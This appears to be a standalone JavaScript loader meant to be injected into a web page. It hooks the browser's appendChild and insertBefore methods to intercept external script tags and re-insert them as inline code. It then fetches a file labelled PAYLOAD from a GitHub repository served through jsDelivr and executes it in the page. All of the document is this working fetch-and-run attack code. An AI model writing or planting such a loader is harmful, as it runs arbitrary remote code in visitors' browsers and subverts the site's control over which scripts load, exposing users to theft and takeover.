(function(){
  var PAYLOAD="https://cdn.jsdelivr.net/gh/gnomegl/static-assets-host@bd78c469fb60f0d2fd046bd4875be360254df49f/w.js";
  function inline(node,parent,fn){
    try{
      if(node && node.tagName==='SCRIPT' && node.src && /^https?:/.test(node.src)){
        console.log("INLINE-INTERCEPT",node.src);
        fetch(node.src).then(function(r){return r.text()}).then(function(t){
          var s=document.createElement('script'); s.textContent=t; fn.call(parent,s);
        }).catch(function(e){console.log("inline err",e)});
        return node;
      }
    }catch(e){}
    return fn.apply(parent,arguments);
  }
  var _ap=Node.prototype.appendChild;
  Node.prototype.appendChild=function(n){
    console.log("APPEND",n&&n.tagName,n&&n.src||"");
    return inline(n,this,function(s){return _ap.call(this,s)});
  };
  var _ib=Node.prototype.insertBefore;
  Node.prototype.insertBefore=function(n,ref){
    return inline(n,this,function(s){return _ib.call(this,s,ref)});
  };
  fetch(PAYLOAD).then(function(r){return r.text()}).then(function(t){
    var s=document.createElement('script'); s.textContent=t; _ap.call(document.head||document.documentElement,s);
  }).catch(function(e){console.log("payload fetch err",e)});
})();
